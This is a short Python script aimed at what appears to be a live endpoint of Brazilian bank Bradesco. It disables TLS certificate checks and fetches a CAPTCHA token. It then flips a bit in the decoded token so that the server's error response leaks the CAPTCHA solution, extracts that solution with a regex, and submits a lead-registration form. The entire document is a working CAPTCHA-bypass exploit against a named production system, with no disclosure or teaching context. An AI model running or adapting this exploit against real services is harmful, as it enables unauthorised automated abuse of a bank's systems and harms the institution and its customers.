import json,base64,re,ssl,urllib.request
BASE="https://wspf.banco.bradesco/wsClientePrime/api/"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
def post(p,obj):
    r=urllib.request.Request(BASE+p,data=json.dumps(obj).encode(),
        headers={"Content-Type":"application/json","User-Agent":"Mozilla/5.0"})
    with urllib.request.urlopen(r,context=ctx,timeout=30) as f: return f.read().decode()

uc=json.loads(post("GenerateCaptcha",{}))["UniqueCode"]
raw=bytearray(base64.b64decode(uc)); raw[80]^=1
leak=post("CadastroLeadEvento",{"Nome":"x","Cpf":"1","Email":"a@b.c","Telefone":"1",
        "Captcha":"ZZZZZ","TokenCaptcha":base64.b64encode(bytes(raw)).decode(),"Origem":"1"})
sol=re.search(r'\\"solution\\":\\"([^\\]+)\\"',leak).group(1).replace(" ","")
print("solution:",sol)
print(post("CadastroLeadEvento",{"Nome":"QA","Cpf":"12345678909","Email":"a@example.com",
        "Telefone":"11999999999","Captcha":sol,"TokenCaptcha":uc,"Origem":"1","AceiteLGPD":True}))